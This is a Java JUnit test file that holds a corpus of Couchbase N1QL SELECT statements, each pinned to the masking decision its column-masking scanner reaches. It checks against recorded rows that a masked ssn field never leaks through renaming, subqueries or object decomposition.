package com.bablsoft.accessflow.engine.couchbase;

import com.bablsoft.accessflow.core.api.ColumnMaskDirective;
import com.bablsoft.accessflow.core.api.ColumnMasker;
import com.bablsoft.accessflow.core.api.InvalidSqlException;
import com.bablsoft.accessflow.core.api.MaskingStrategy;
import com.bablsoft.accessflow.core.api.SelectExecutionResult;
import org.junit.jupiter.api.Test;
import org.junit.jupiter.params.ParameterizedTest;
import org.junit.jupiter.params.provider.MethodSource;

import java.io.IOException;
import java.io.UncheckedIOException;
import java.time.Duration;
import java.util.ArrayList;
import java.util.List;
import java.util.Locale;
import java.util.Map;
import java.util.TreeSet;
import java.util.UUID;

import static org.assertj.core.api.Assertions.assertThat;

/**
 * Statement-shape corpus for column masking. The collection {@code users} carries the policy
 * {@code users.ssn → EMAIL}; every {@code ssn} there holds a value with the marker
 * {@value #MARKER}, as does the {@code ssn} of {@code accounts} with {@value #OTHER_MARKER}.
 * Each statement is pinned to what {@link CouchbaseMaskScan} decides for it, in the notation of
 * {@link CouchbaseMaskScanTest}, or to {@code rejected} when the parser refuses it.
 *
 * <p>The invariant is checked on real rows: {@code mask-shape-corpus-rows.json} holds what
 * Couchbase Server returns for each statement with no mask at all
 * ({@link CouchbaseMaskShapeCorpusIntegrationTest} compares the file with a live server on every
 * run, and rewrites it when asked). Mapped through the statement's plan, no value and no field
 * name of any result may still hold a marked value, whole or in part.
 */
class CouchbaseMaskShapeCorpusTest {

    /** Part of every {@code users.ssn}, chosen so that upper-casing, cutting or reversing it shows. */
    static final String MARKER = "zq7";
    private static final String MARKER_REVERSED = "7qz";
    /** Part of every {@code accounts.ssn}. */
    static final String OTHER_MARKER = "acct9";
    /** Part of every {@code users.profile.ssn}, a field {@code users.ssn} does not cover. */
    static final String NESTED_MARKER = "nst4";

    static final UUID POLICY_ID = UUID.fromString("00000000-0000-0000-0000-0000000055e1");
    static final ColumnMaskDirective POLICY =
            new ColumnMaskDirective("users.ssn", MaskingStrategy.EMAIL, Map.of(), POLICY_ID);

    /** Written with no keyspace: {@code profile} may be one, or the parent of the field. */
    static final ColumnMaskDirective NESTED_POLICY = new ColumnMaskDirective("profile.ssn",
            MaskingStrategy.EMAIL, Map.of(),
            UUID.fromString("00000000-0000-0000-0000-0000000055e2"));

    static final String ROWS_RESOURCE = "mask-shape-corpus-rows.json";
    static final String REJECTED = "rejected";

    record Shape(String category, String expected, String sql) {

        @Override
        public String toString() {
            return category + ": " + CouchbaseRowSecurityShapeCorpusTest.visible(sql);
        }
    }

    private static final CouchbaseQueryParser PARSER =
            new CouchbaseQueryParser(TestMessages.keyEcho());
    private static final CouchbaseResultMapper MAPPER = new CouchbaseResultMapper();
    private static final Map<String, Object> RECORDED = recorded();

    @ParameterizedTest(name = "[{index}] {0}")
    @MethodSource("corpus")
    void everyShapeIsDecidedAsPinned(Shape shape) {
        assertThat(decide(shape.sql())).as("%s", shape).isEqualTo(shape.expected());
    }

    /** The policy on {@code users.ssn}: nothing of a marked value may come back. */
    @ParameterizedTest(name = "[{index}] {0}")
    @MethodSource("accepted")
    void noRecordedResultKeepsAMaskedValue(Shape shape) {
        var rows = recordedRows(shape);
        if (rows == null) {
            return;
        }
        var result = map(shape.sql(), rows, List.of(), List.of(POLICY));
        assertThat(leaks(result, MARKER, MARKER_REVERSED)).as("%s%n  recorded: %s%n  mapped: %s",
                shape, rows, result.rows()).isEmpty();
    }

    /** A bare restricted column covers the field in every keyspace and at every depth. */
    @ParameterizedTest(name = "[{index}] {0}")
    @MethodSource("accepted")
    void noRecordedResultKeepsABareRestrictedValue(Shape shape) {
        var rows = recordedRows(shape);
        if (rows == null) {
            return;
        }
        var result = map(shape.sql(), rows, List.of("ssn"), List.of());
        assertThat(leaks(result, MARKER, MARKER_REVERSED, OTHER_MARKER, NESTED_MARKER))
                .as("%s%n  recorded: %s%n  mapped: %s", shape, rows, result.rows()).isEmpty();
    }

    /**
     * A rule on the nested field, written without a keyspace: wherever the documents go, moved
     * or taken apart, the nested value never comes back.
     */
    @ParameterizedTest(name = "[{index}] {0}")
    @MethodSource("accepted")
    void noRecordedResultKeepsANestedMaskedValue(Shape shape) {
        var rows = recordedRows(shape);
        if (rows == null) {
            return;
        }
        var result = map(shape.sql(), rows, List.of(), List.of(NESTED_POLICY));
        assertThat(leaks(result, NESTED_MARKER))
                .as("%s%n  recorded: %s%n  mapped: %s", shape, rows, result.rows()).isEmpty();
    }

    @Test
    void aRuleOnTheNestedFieldIsPinnedWhereItsKeyspaceCannotBeTold() {
        var pinned = Map.of(
                "SELECT ENCODE_JSON(u) AS s FROM users u", "s:***",
                "SELECT OBJECT_VALUES(u) AS s FROM users u", "s:***",
                "SELECT RAW OBJECT_VALUES(u) FROM users u", "whole/value",
                "SELECT ENCODE_JSON(u.profile) AS s FROM users u", "s:***",
                "SELECT u.profile AS p FROM users u", "+follow",
                "SELECT u AS doc, u.name FROM users u", "+tail",
                "SELECT u.profile FROM users u", "untouched",
                "SELECT * FROM users u", "untouched");
        var statements = corpus().stream().map(Shape::sql).toList();
        pinned.forEach((sql, expected) -> {
            assertThat(statements).contains(sql);
            assertThat(CouchbaseMaskScanTest.outcome(CouchbaseMaskScan.plan(
                    PARSER.parseStatement(sql), List.of(), List.of(NESTED_POLICY))))
                    .as(sql).isEqualTo(expected);
        });
    }

    /**
     * A statement that names {@code ssn} is traced in whatever keyspace it reads, as the mapper
     * masks the field under its own name there, and a document that is taken apart is masked
     * whatever keyspace it is from. Only a document of another keyspace that is moved, its field
     * names intact, is outside a rule written for {@code users}.
     */
    @Test
    void aRuleForOneKeyspaceFollowsItsNamedFieldButNotAnotherKeyspacesDocuments() {
        // the server answers NULL for TOSTRING of an object: pinned, but it returns nothing
        var returnsNothing = "SELECT TOSTRING(a) AS s FROM accounts a";
        for (var shape : corpus()) {
            if (!shape.category().equals("other keyspace") || shape.sql().equals(returnsNothing)) {
                continue;
            }
            var rows = recordedRows(shape);
            assertThat(rows).as("%s", shape).isNotNull();
            assertThat(String.valueOf(rows).toLowerCase(Locale.ROOT)).as("%s", shape)
                    .contains(OTHER_MARKER);
            var result = map(shape.sql(), rows, List.of(), List.of(POLICY));
            // "+tail": a document that is only moved, which a rule for another keyspace leaves
            boolean masked = !shape.expected().equals("+tail");
            assertThat(leaks(result, OTHER_MARKER).isEmpty())
                    .as("%s%n  mapped: %s", shape, result.rows()).isEqualTo(masked);
        }
    }

    @Test
    void theRecordedRowsCoverTheCorpus() {
        var statements = new TreeSet<String>();
        accepted().forEach(shape -> statements.add(shape.sql()));
        assertThat(RECORDED.keySet()).containsExactlyInAnyOrderElementsOf(statements);
        long returning = accepted().stream()
                .filter(shape -> String.valueOf(recordedRows(shape)).toLowerCase(Locale.ROOT)
                        .contains(MARKER)).count();
        assertThat(returning).isGreaterThanOrEqualTo(100);
    }

    @Test
    void corpusIsBroadAndReachesEveryOutcome() {
        assertThat(corpus()).hasSizeGreaterThanOrEqualTo(150);
        assertThat(corpus()).extracting(Shape::sql).doesNotHaveDuplicates();
        var pinned = corpus().stream().map(Shape::expected).toList();
        assertThat(pinned).contains(REJECTED, "untouched", "whole", "whole/value", "+follow");
        assertThat(pinned).anyMatch(outcome -> outcome.contains(":EMAIL"));
        assertThat(pinned).anyMatch(outcome -> outcome.contains(":***"));
        assertThat(pinned).anyMatch(outcome -> outcome.contains("+$n"));
        assertThat(pinned).anyMatch(outcome -> outcome.contains("~"));
    }

    // ---- the executor's own sequence: parse, plan, map -------------------------------------------

    static String decide(String sql) {
        CouchbaseStatement statement;
        try {
            statement = PARSER.parseStatement(sql);
        } catch (InvalidSqlException ex) {
            return REJECTED;
        }
        return CouchbaseMaskScanTest.outcome(
                CouchbaseMaskScan.plan(statement, List.of(), List.of(POLICY)));
    }

    static SelectExecutionResult map(String sql, List<Object> rows, List<String> restricted,
                                     List<ColumnMaskDirective> masks) {
        var statement = PARSER.parseStatement(sql);
        var unwrapKey = statement.targetAlias() != null ? statement.targetAlias()
                : statement.target() != null ? statement.target().lastSegment() : null;
        return MAPPER.materialize(rows, unwrapKey, 1000, Duration.ZERO, restricted, masks,
                CouchbaseMaskScan.plan(statement, restricted, masks));
    }

    /** Every field name and value of the result that holds one of the markers, in any case. */
    static List<String> leaks(SelectExecutionResult result, String... markers) {
        var found = new ArrayList<String>();
        result.columns().forEach(column -> collect(column.name(), markers, found));
        result.rows().forEach(row -> row.forEach(cell -> collect(cell, markers, found)));
        return found;
    }

    private static void collect(Object value, String[] markers, List<String> found) {
        if (value instanceof Map<?, ?> map) {
            map.forEach((key, inner) -> {
                collect(key, markers, found);
                collect(inner, markers, found);
            });
        } else if (value instanceof List<?> list) {
            list.forEach(inner -> collect(inner, markers, found));
        } else if (value != null) {
            var text = String.valueOf(value).toLowerCase(Locale.ROOT);
            for (var marker : markers) {
                if (text.contains(marker)) {
                    found.add(String.valueOf(value));
                    return;
                }
            }
        }
    }

    static List<Shape> accepted() {
        return corpus().stream().filter(shape -> !shape.expected().equals(REJECTED)).toList();
    }

    /** The rows the server returned for a statement, or {@code null} when it refused it. */
    @SuppressWarnings("unchecked")
    static List<Object> recordedRows(Shape shape) {
        return (List<Object>) RECORDED.get(shape.sql());
    }

    @SuppressWarnings("unchecked")
    private static Map<String, Object> recorded() {
        try (var in = CouchbaseMaskShapeCorpusTest.class.getClassLoader()
                .getResourceAsStream(ROWS_RESOURCE)) {
            if (in == null) {
                throw new IllegalStateException(ROWS_RESOURCE + " is missing");
            }
            return (Map<String, Object>) CouchbaseJson.parseRow(in.readAllBytes());
        } catch (IOException e) {
            throw new UncheckedIOException(e);
        }
    }

    @Test
    void aMaskedCellIsNeverMistakenForALeak() {
        // the two renderings a masked value has here must pass the leak check themselves
        assertThat(ColumnMasker.FULL_MASK.toLowerCase(Locale.ROOT)).doesNotContain(MARKER);
        assertThat(ColumnMasker.apply(MaskingStrategy.EMAIL, "zq7secret.ada@corp.example",
                Map.of())).isEqualTo("z***@corp.example").doesNotContain(MARKER);
    }

    // ---- the corpus -----------------------------------------------------------------------------

    static List<Shape> corpus() {
        var shapes = new ArrayList<Shape>();
        underItsOwnName(shapes);
        notReturned(shapes);
        renamed(shapes);
        computed(shapes);
        movedDocuments(shapes);
        takenApart(shapes);
        spellings(shapes);
        notTakenApart(shapes);
        otherKeyspace(shapes);
        rejected(shapes);
        return List.copyOf(shapes);
    }

    /** The field comes back as {@code ssn}, where the mapper has always masked it. */
    private static void underItsOwnName(List<Shape> shapes) {
        var c = "own name";
        add(shapes, c, "untouched",
                "SELECT * FROM users",
                "SELECT * FROM users u",
                "SELECT * FROM users AS u WHERE u.age > 1 ORDER BY u.name LIMIT 10",
                "SELECT * FROM users u USE KEYS ['u::1', 'u::2']",
                "SELECT DISTINCT * FROM users u",
                "SELECT u.* FROM users u",
                "SELECT users.* FROM users",
                "SELECT u.*, u.age + 1 AS older FROM users u",
                "SELECT RAW u FROM users u",
                "SELECT VALUE u FROM users u",
                "SELECT ELEMENT users FROM users",
                "SELECT d.* FROM users AS d ORDER BY d.name",
                "SELECT * FROM default:itest._default.users");
        add(shapes, c, "ssn:EMAIL",
                "SELECT u.name, u.ssn FROM users u",
                "SELECT name, ssn FROM users",
                "SELECT ssn FROM users WHERE age > 30",
                "SELECT u.ssn FROM users u ORDER BY u.ssn",
                "SELECT DISTINCT u.ssn FROM users u",
                "SELECT ALL u.ssn FROM users u",
                "SELECT users.ssn FROM users",
                "SELECT u.ssn FROM itest._default.users u",
                "SELECT u.ssn FROM users u USE KEYS 'u::1'",
                "SELECT (u.ssn) FROM users u",
                "SELECT u.ssn AS ssn FROM users u",
                "SELECT u.ssn, COUNT(*) AS n FROM users u GROUP BY u.ssn",
                "SELECT u.ssn FROM users u UNION SELECT o.item FROM orders o",
                "SELECT u.name, u.ssn FROM users u UNION ALL SELECT u.name, u.ssn FROM users u",
                "SELECT u.ssn FROM users u JOIN orders o ON o.uid = META(u).id",
                "SELECT u.ssn, o.item FROM orders o JOIN users u ON KEYS o.uid",
                "WITH c AS (SELECT 1 AS one) FROM users u SELECT u.ssn");
    }

    /** Reading the field to filter, order or group returns nothing of it. */
    private static void notReturned(List<Shape> shapes) {
        var c = "not returned";
        add(shapes, c, "untouched",
                "SELECT u.name FROM users u",
                "SELECT COUNT(*) FROM users",
                "SELECT COUNT(*) AS n FROM users u WHERE u.ssn IS NOT NULL",
                "SELECT u.name FROM users u WHERE u.ssn = 'zq7secret.ada@corp.example'",
                "SELECT u.name FROM users u WHERE u.ssn LIKE 'zq7%' ORDER BY u.ssn",
                "SELECT u.name FROM users u ORDER BY u.ssn DESC LIMIT 3 OFFSET 0",
                "SELECT u.team, COUNT(*) AS n FROM users u GROUP BY u.team HAVING MAX(u.ssn) > 'a'",
                "SELECT u.team FROM users u GROUP BY u.team, u.ssn",
                "SELECT u.name, o.item FROM users u JOIN orders o ON o.buyer = u.name AND u.ssn"
                        + " IS VALUED",
                "SELECT o.item FROM orders o WHERE o.buyer IN (SELECT RAW u.name FROM users u"
                        + " WHERE u.ssn IS VALUED)",
                "SELECT u.name FROM users u WHERE ANY t IN u.tags SATISFIES t != u.ssn END",
                "SELECT u.name FROM users u LET k = 1 WHERE u.ssn IS VALUED",
                "SELECT (SELECT RAW o.item FROM orders o WHERE o.buyer != u.ssn) AS items FROM"
                        + " users u",
                "SELECT u.name, UPPER(u.name) AS n, u.age + 1 AS a FROM users u",
                "SELECT u.profile FROM users u",
                "SELECT u.tags[0] AS first_tag, u.profile.city FROM users u",
                "SELECT RAW u.name FROM users u",
                "SELECT META(u).id AS id, u.name FROM users u",
                "SELECT OBJECT_NAMES(u) AS s FROM users u",
                "SELECT OBJECT_LENGTH(u) AS s, TYPE(u) AS t FROM users u",
                "SELECT 'ssn' AS label, u.name FROM users u",
                "SELECT u.name FROM users u /* u.ssn AS x */ -- , u.ssn\n",
                // the nested profile.ssn is another field than users.ssn
                "SELECT u.profile AS p FROM users u",
                "SELECT ENCODE_JSON(u.profile) AS s FROM users u");
    }

    /** The field under another name: it keeps the strategy of its own policy. */
    private static void renamed(List<Shape> shapes) {
        var c = "renamed";
        add(shapes, c, "x:EMAIL",
                "SELECT u.ssn AS x FROM users u",
                "SELECT ssn AS x FROM users",
                "SELECT users.ssn AS x FROM users",
                "SELECT u.name, u.ssn AS x FROM users AS u WHERE u.age > 1 ORDER BY x LIMIT 5",
                "SELECT DISTINCT u.ssn AS x FROM users u",
                "SELECT (u.ssn) AS x FROM users u",
                "SELECT u.ssn AS x FROM itest._default.users u",
                "SELECT u.ssn AS x FROM default:itest._default.users AS u",
                "SELECT ssn AS x FROM default:itest._default.users",
                "SELECT users.ssn AS x FROM default : itest._default.users",
                "SELECT u.ssn AS x FROM users u UNNEST u.tags t",
                "SELECT u.ssn AS x FROM orders o JOIN users u ON KEYS o.uid",
                "SELECT u.ssn AS x, o.item FROM users u, orders o",
                "SELECT x FROM users u LET x = u.ssn",
                "SELECT x, u.name FROM users u LET k = 1, x = u.ssn WHERE x IS VALUED",
                "SELECT x FROM users u GROUP BY u.ssn AS x",
                "SELECT x, COUNT(*) AS n FROM users u GROUP BY u.ssn x",
                "SELECT d.x FROM (SELECT u.ssn AS x FROM users u) d",
                "SELECT d.x FROM (SELECT u.ssn AS x, u.name FROM users u) AS d WHERE d.name"
                        + " IS VALUED",
                "SELECT x FROM (SELECT u.ssn AS x FROM users u) d",
                "SELECT t.x FROM (SELECT d.x FROM (SELECT u.ssn AS x FROM users u) d) t",
                "WITH c AS (SELECT u.ssn AS x FROM users u) SELECT c.x FROM c",
                "WITH c AS (SELECT u.ssn AS x FROM users u) SELECT x FROM c",
                "SELECT j.x FROM orders o JOIN (SELECT u.ssn AS x, u.name FROM users u) j ON"
                        + " j.name = o.buyer",
                "SELECT t.x FROM users u UNNEST (SELECT u.ssn AS x) t",
                "SELECT o.item AS x FROM orders o UNION SELECT u.ssn AS x FROM users u",
                "SELECT u.ssn AS x FROM users u UNION ALL SELECT o.item AS x FROM orders o",
                "SELECT u.name AS x FROM users u INTERSECT SELECT u.ssn AS x FROM users u",
                "SELECT u.ssn AS x FROM users u EXCEPT SELECT o.item AS x FROM orders o",
                "SELECT o.item AS x FROM orders o UNION (SELECT u.ssn AS x FROM users u)",
                "WITH c AS (SELECT 1 AS one) FROM users u SELECT u.ssn AS x",
                "SELECT u.ssn AS x FROM users u WHERE u.ssn = 'zq7secret.ada@corp.example'",
                "SELECT u.ssn AS x FROM users u UNION SELECT u.ssn AS x FROM users u ORDER BY x"
                        + " LIMIT 2",
                // CROSS and FULL are not reserved: here they are aliases, not join words
                "SELECT cross.ssn AS x FROM users cross",
                "SELECT full.ssn AS x FROM users full JOIN orders o ON o.uid = META(full).id");
        add(shapes, c, "ssn:EMAIL x:EMAIL +$n",
                "SELECT u.ssn x FROM users u",
                "SELECT u.name, u.ssn x FROM users u ORDER BY x");
        add(shapes, c, "y:EMAIL ~x:EMAIL",
                "SELECT x AS y FROM users u LET x = u.ssn",
                "SELECT d.x AS y FROM (SELECT u.ssn AS x FROM users u) AS d",
                "SELECT t.y FROM (SELECT d.x AS y FROM (SELECT u.ssn AS x FROM users u) d) t",
                "WITH c AS (SELECT u.ssn AS x FROM users u) SELECT k.x AS y FROM c k",
                "WITH a AS (SELECT u.ssn AS x FROM users u), b AS (SELECT a2.x AS y FROM a a2)"
                        + " SELECT b2.y FROM b b2");
        add(shapes, c, "y:EMAIL ~ssn:EMAIL",
                "SELECT d.ssn AS y FROM (SELECT u.ssn FROM users u) d",
                "SELECT x.ssn AS y FROM users u LEFT JOIN LATERAL (SELECT u.ssn) x ON TRUE");
        add(shapes, c, "y:EMAIL",
                "SELECT d.ssn AS y FROM (SELECT u.* FROM users u) d",
                "SELECT d.ssn AS y FROM (SELECT RAW u FROM users u) d",
                "SELECT p.ssn AS y FROM users u UNNEST [u] p",
                "SELECT a.ssn AS y FROM users u, [u] a",
                "SELECT `u`.`ssn` AS `y` FROM `users` `u`");
        add(shapes, c, "~ssn:EMAIL +follow",
                "SELECT d FROM (SELECT u.ssn FROM users u) d",
                "SELECT (SELECT u.ssn, u.name FROM users u) AS found",
                "WITH c AS (SELECT u.ssn FROM users u) SELECT k AS found FROM c k");
        // the rows of a sub-query, whole: the name it gave the field is followed into them
        add(shapes, c, "~x:EMAIL +follow",
                "SELECT d FROM (SELECT u.ssn AS x FROM users u) d",
                "SELECT * FROM (SELECT u.ssn AS x FROM users u) d",
                "SELECT d.* FROM (SELECT u.ssn AS x FROM users u) d",
                "SELECT d.*, 1 AS one FROM (SELECT u.ssn AS x, u.name FROM users u) d",
                "WITH c AS (SELECT u.ssn AS x FROM users u) SELECT c",
                "WITH c AS (SELECT u.ssn AS x FROM users u) SELECT k FROM c k",
                "SELECT IFMISSING(d.zzz, d) AS w FROM (SELECT u.ssn AS x FROM users u) d",
                "SELECT j FROM orders o JOIN (SELECT u.ssn AS x, u.name FROM users u) j ON"
                        + " j.name = o.buyer");
    }

    /** A value made from the field is {@code ***}, never the policy's strategy. */
    private static void computed(List<Shape> shapes) {
        var c = "computed";
        add(shapes, c, "s:***",
                "SELECT u.name, UPPER(u.ssn) AS s FROM users u",
                "SELECT LOWER(ssn) AS s FROM users",
                "SELECT REVERSE(u.ssn) AS s FROM users u",
                "SELECT SUBSTR(u.ssn, 0, 3) AS s FROM users u",
                "SELECT u.ssn || '' AS s FROM users u",
                "SELECT '' || u.ssn || '!' AS s FROM users u",
                "SELECT CONCAT(u.name, ':', u.ssn) AS s FROM users u",
                "SELECT u.ssn = 'x' AS s FROM users u",
                "SELECT u.ssn IS NOT NULL AS s FROM users u",
                "SELECT LENGTH(u.ssn) AS s FROM users u",
                "SELECT CASE WHEN u.age > 30 THEN u.ssn ELSE 'none' END AS s FROM users u",
                "SELECT CASE WHEN u.ssn LIKE 'zq7%' THEN 1 ELSE 0 END AS s FROM users u",
                "SELECT IFMISSINGORNULL(u.ssn, 'none') AS s FROM users u",
                "SELECT COUNT(u.ssn) AS s FROM users u",
                "SELECT MAX(u.ssn) AS s FROM users u",
                "SELECT MIN(u.ssn) AS s, u.team FROM users u GROUP BY u.team",
                "SELECT ARRAY_AGG(u.ssn) AS s FROM users u",
                "SELECT ARRAY_AGG(DISTINCT u.ssn) AS s FROM users u",
                "SELECT {'x': u.ssn} AS s FROM users u",
                "SELECT {u.ssn} AS s FROM users u",
                "SELECT {u.ssn: 1} AS s FROM users u",
                "SELECT {'a': {'b': [u.ssn]}} AS s FROM users u",
                "SELECT [u.ssn] AS s FROM users u",
                "SELECT [u.name, u.ssn] AS s FROM users u",
                "SELECT [u.ssn][0] AS s FROM users u",
                "SELECT u.ssn.part AS s FROM users u",
                "SELECT SPLIT(u.ssn, '@')[0] AS s FROM users u",
                "SELECT TOSTRING(u.ssn) AS s, u.name FROM users u",
                "SELECT ENCODE_JSON(u.ssn) AS s FROM users u",
                "SELECT (SELECT RAW x.ssn FROM users x) AS s",
                "SELECT (SELECT RAW x.ssn FROM users x ORDER BY x.name)[0] AS s",
                "SELECT ARRAY v.ssn FOR v IN [u] END AS s FROM users u",
                "SELECT FIRST v FOR v IN [u.ssn] END AS s FROM users u",
                "SELECT ANY v IN [u.ssn] SATISFIES v LIKE 'zq7%' END AS s FROM users u",
                "SELECT OBJECT_PUT(u, 'q', u.ssn) AS s FROM users u",
                "SELECT s FROM users u LET s = LOWER(u.ssn)",
                "SELECT u.team, s FROM users u GROUP BY u.team LETTING s = MAX(u.ssn)",
                "SELECT s FROM users u UNNEST [u.ssn] s",
                "SELECT s FROM users u UNNEST SPLIT(u.ssn, '@') AS s",
                "SELECT o.item AS s FROM orders o EXCEPT SELECT UPPER(u.ssn) AS s FROM users u",
                "SELECT d.s FROM (SELECT UPPER(u.ssn) AS s FROM users u) d",
                "SELECT s FROM (SELECT RAW u.ssn FROM users u) s",
                "WITH s AS (SELECT RAW u.ssn FROM users u) SELECT s",
                // a path in FROM that goes through the field reads its value, not a keyspace
                "SELECT s FROM users, users.ssn s",
                "SELECT s FROM users u, u.ssn AS s");
        add(shapes, c, "x:*** ~t:***",
                "SELECT t AS x FROM users, users.ssn t",
                "SELECT t AS x FROM users u, u.ssn t");
        add(shapes, c, "x:*** ~a:***",
                "SELECT a.b.c AS x FROM users u LET a = {'b': {'c': u.ssn}}");
        add(shapes, c, "+$n",
                "SELECT UPPER(u.ssn) FROM users u",
                "SELECT {'x': u.ssn}, [u.ssn], u.name FROM users u",
                "SELECT u.name, (SELECT RAW x.ssn FROM users x) FROM users u");
        add(shapes, c, "ssn:*** +$n",
                "SELECT u.name, u.ssn || '' FROM users u",
                "SELECT NOT u.ssn FROM users u",
                "SELECT (u).ssn || '' FROM users u");
        add(shapes, c, "part:*** ~s:EMAIL",
                "SELECT s.part FROM users u LET s = u.ssn");
        add(shapes, c, "y:*** ~x:EMAIL",
                "WITH c AS (SELECT u.ssn AS x FROM users u ORDER BY u.name) SELECT c[0].x AS y",
                "SELECT d.x || '' AS y FROM (SELECT u.ssn AS x FROM users u) d");
        add(shapes, c, "y:*** ~s:***",
                "SELECT d.s AS y FROM (SELECT UPPER(u.ssn) AS s FROM users u) d");
        add(shapes, c, "y:*** ~s:*** ~v:***",
                "WITH s AS (SELECT RAW u.ssn FROM users u) SELECT v AS y FROM s v");
        add(shapes, c, "s:*** ~inner_x:EMAIL",
                "SELECT (SELECT x.ssn AS inner_x FROM users x WHERE x.ssn = u.ssn)[0].inner_x"
                        + " AS s FROM users u");
        add(shapes, c, "~x:*** +follow",
                "SELECT d.* FROM (SELECT UPPER(u.ssn) AS x FROM users u) d",
                "SELECT d FROM (SELECT {'in': u.ssn} AS x FROM users u) d");
        add(shapes, c, "+follow +$n",
                "SELECT d FROM (SELECT UPPER(u.ssn) FROM users u) d");
        add(shapes, c, "~ssn:*** +follow +$n",
                "SELECT d.* FROM (SELECT u.ssn || '' FROM users u) d");
        // a scalar with no name, and a spread whose field names cannot be told apart
        add(shapes, c, "whole/value",
                "SELECT RAW u.ssn FROM users u",
                "SELECT VALUE u.ssn FROM users u",
                "SELECT ELEMENT ssn FROM users",
                "SELECT DISTINCT RAW u.ssn FROM users u",
                "SELECT RAW UPPER(u.ssn) FROM users u",
                "SELECT RAW {'x': u.ssn} FROM users u",
                "SELECT RAW [u.name, u.ssn] FROM users u",
                "SELECT RAW x FROM users u LET x = u.ssn",
                "SELECT RAW d.x FROM (SELECT u.ssn AS x FROM users u) d",
                "SELECT RAW (SELECT RAW x.ssn FROM users x)",
                "SELECT u.name FROM users u UNION SELECT RAW u.ssn FROM users u",
                "SELECT d.* FROM (SELECT RAW u.ssn FROM users u) d",
                "SELECT x.* FROM users u LET x = {'k': u.ssn}",
                "SELECT OBJECT_ADD({}, u.ssn, 1).* FROM users u",
                "SELECT RAW OBJECT_ADD({}, u.ssn, 1) FROM users u");
    }

    /** A document that is moved keeps its field names, and the mapper follows them. */
    private static void movedDocuments(List<Shape> shapes) {
        var c = "moved document";
        add(shapes, c, "+follow",
                "SELECT u FROM users u",
                "SELECT users FROM users",
                "SELECT u AS doc, u.name FROM users u",
                "SELECT d FROM users AS d WHERE d.age > 1",
                "SELECT {'wrapped': u} AS w FROM users u",
                "SELECT {'a': {'b': [u]}} AS w FROM users u",
                "SELECT [u] AS w FROM users u",
                "SELECT [u][0] AS w FROM users u",
                "SELECT ARRAY_AGG(u) AS w FROM users u",
                "SELECT IFMISSING(u.zzz, u) AS w FROM users u",
                "SELECT CASE WHEN u.age > 0 THEN u END AS w FROM users u",
                "SELECT FIRST v FOR v IN [u] END AS w FROM users u",
                "SELECT ARRAY v FOR v IN [u] END AS w FROM users u",
                "SELECT ARRAY {'in': v} FOR v IN [u] WHEN v.age > 0 END AS w FROM users u",
                "SELECT SELF FROM users u",
                "SELECT * FROM users u JOIN orders o ON o.uid = META(u).id",
                "SELECT * FROM orders o JOIN users u ON KEYS o.uid",
                "SELECT * FROM users u, orders o",
                "SELECT * FROM users u UNNEST u.tags t",
                "SELECT * FROM users u LEFT OUTER UNNEST u.tags AS t",
                "SELECT * FROM users u LET x = 1",
                "SELECT *, u.age + 1 AS older FROM users u",
                "SELECT * FROM users a, users b WHERE a.name < b.name",
                "SELECT o.item, us FROM orders o NEST users us ON KEYS o.uid",
                "SELECT * FROM orders o NEST users us ON KEYS o.uid",
                "SELECT g FROM users u GROUP BY u.team GROUP AS g",
                "SELECT x FROM users u LET x = u",
                "SELECT x.name, x FROM users u LET x = {'copy': u}",
                "SELECT (SELECT RAW x FROM users x) AS docs",
                "SELECT (SELECT x.* FROM users x) AS docs",
                "SELECT (SELECT x FROM users x ORDER BY x.name)[0] AS first_doc",
                "SELECT d FROM (SELECT x.* FROM users x) d",
                "SELECT * FROM (SELECT x.* FROM users x) d",
                "SELECT * FROM (SELECT * FROM users x) d",
                "SELECT d.* FROM (SELECT * FROM users x) d",
                "SELECT d.x.name, d FROM (SELECT x FROM users x) d",
                "SELECT d.* FROM (SELECT RAW x FROM users x) d",
                "WITH c AS (SELECT x.* FROM users x) SELECT c",
                "WITH c AS (SELECT RAW x FROM users x) SELECT k AS doc FROM c k",
                "SELECT RAW {'w': u} FROM users u",
                "SELECT RAW [u] FROM users u",
                "SELECT RAW (SELECT RAW x FROM users x)",
                "SELECT u.name FROM users u UNION SELECT u AS name FROM users u",
                "SELECT full FROM users full JOIN orders o ON o.uid = META(full).id",
                "SELECT users FROM default:itest._default.users",
                "SELECT cross FROM users cross",
                "SELECT d.* FROM users u, [u] d",
                "SELECT i FROM itest._default.users, users.tags i");
    }

    /** What turns field names into data, or a document into text: {@code ***}. */
    private static void takenApart(List<Shape> shapes) {
        var c = "taken apart";
        add(shapes, c, "s:***",
                "SELECT OBJECT_VALUES(u) AS s FROM users u",
                "SELECT OBJECT_PAIRS(u) AS s FROM users u",
                "SELECT OBJECT_INNER_VALUES(u) AS s FROM users u",
                "SELECT OBJECT_INNER_PAIRS(u) AS s FROM users u",
                "SELECT TOSTRING(u) AS s FROM users u",
                "SELECT ENCODE_JSON(u) AS s FROM users u",
                "SELECT JSON_ENCODE(users) AS s FROM users",
                "SELECT ENCODE_JSON([u]) AS s FROM users u",
                "SELECT ENCODE_JSON({'in': u}) AS s FROM users u",
                "SELECT TOKENS(u) AS s FROM users u",
                "SELECT PAIRS(u) AS s FROM users u",
                "SELECT OBJECT_RENAME(u, 'ssn', 'x') AS s FROM users u",
                "SELECT OBJECT_REPLACE(u, 'never', 'x') AS s FROM users u",
                "SELECT OBJECT_REMOVE(u, 'name') AS s FROM users u",
                "SELECT OBJECT_PUT(u, 'q', 1) AS s FROM users u",
                "SELECT OBJECT_ADD(u, 'q', 1) AS s FROM users u",
                "SELECT OBJECT_CONCAT(u, {'q': 1}) AS s FROM users u",
                "SELECT u.['ssn'] AS s FROM users u",
                "SELECT u.['s' || 'sn'] AS s FROM users u",
                "SELECT u.[LOWER('SSN')] AS s FROM users u",
                "SELECT ARRAY v FOR v WITHIN u END AS s FROM users u",
                "SELECT ARRAY v FOR k:v IN u END AS s FROM users u",
                "SELECT ARRAY [k, v] FOR k:v IN u WHEN k != 'name' END AS s FROM users u",
                "SELECT OBJECT v.name: v.val FOR v IN OBJECT_PAIRS(u) END AS s FROM users u",
                "SELECT FIRST v.val FOR v IN OBJECT_PAIRS(u) WHEN v.name = 'ssn' END AS s FROM"
                        + " users u",
                "SELECT ANY v WITHIN u SATISFIES v LIKE 'zq7%' END AS s FROM users u",
                "SELECT UPPER(OBJECT_VALUES(u)[3]) AS s FROM users u",
                "SELECT OBJECT_VALUES(u)[3] AS s FROM users u",
                "SELECT OBJECT_VALUES(x) AS s FROM users u LET x = u",
                "SELECT ENCODE_JSON(d) AS s FROM (SELECT x.* FROM users x) d",
